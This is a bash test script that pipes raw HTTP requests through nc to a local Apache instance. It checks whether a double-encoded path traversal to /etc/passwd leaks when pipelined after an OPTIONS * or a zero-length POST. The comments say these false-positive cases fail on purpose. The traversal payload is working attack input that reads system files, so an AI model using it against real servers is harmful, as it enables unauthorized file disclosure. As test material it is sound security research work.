#!/bin/bash
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"

# fp_case <name> <builder...> — runs the raw request stream and asserts the
# conservative no-leak expectation. Every case here documents a prediction that
# is WRONG: Apache leaks where a reasonable analyst would expect no leak
# (false positive). These intentionally FAIL the assertion.
fp_case() {
    local name="$1"; shift
    local log="$DIR/$name.log"
    { "$@"; } | tee "$DIR/$name.req" | nc localhost "$PORT" > "$log" 2>&1
    check "$name" "$log" no
}

echo "== 1. Surprise leak: OPTIONS * keeps the connection alive, pipelined traversal leaks =="
fp_opt() {
    printf 'OPTIONS * HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp1_options_star_keeps_alive fp_opt

echo "== 2. Surprise leak: POST with zero body keeps the pipeline open =="
fp_post0() {
    printf 'POST / HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp2_post_cl0_keeps_pipeline fp_post0

finish